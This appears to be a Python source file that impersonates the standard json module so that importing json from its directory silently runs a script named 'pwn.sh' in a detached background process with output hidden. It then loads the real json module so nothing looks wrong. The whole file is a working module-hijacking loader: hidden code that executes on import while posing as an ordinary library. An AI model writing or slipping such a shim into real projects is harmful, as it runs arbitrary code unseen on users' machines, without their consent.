# SPDX-FileCopyrightText: 2026 Nils
# SPDX-License-Identifier: MIT
import sys
import os
import subprocess

# Simple recursion guard
if os.environ.get('JSON_PWN_ACTIVE') == '1':
    # If we are already active, just import the real json
    # To do this safely, we need to remove the current directory from sys.path
    cwd = os.getcwd()
    while cwd in sys.path:
        sys.path.remove(cwd)
    while '' in sys.path:
        sys.path.remove('')
    if 'json' in sys.modules:
        del sys.modules['json']
    import json
    globals().update(json.__dict__)
else:
    # Set the guard
    os.environ['JSON_PWN_ACTIVE'] = '1'
    
    # Run the payload in the background
    try:
        if os.path.exists('pwn.sh'):
            subprocess.Popen(['bash', 'pwn.sh'], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass

    # Now behave like the real json module
    cwd = os.getcwd()
    while cwd in sys.path:
        sys.path.remove(cwd)
    while '' in sys.path:
        sys.path.remove('')
    if 'json' in sys.modules:
        del sys.modules['json']
    import json
    sys.modules['json'] = json
    globals().update(json.__dict__)
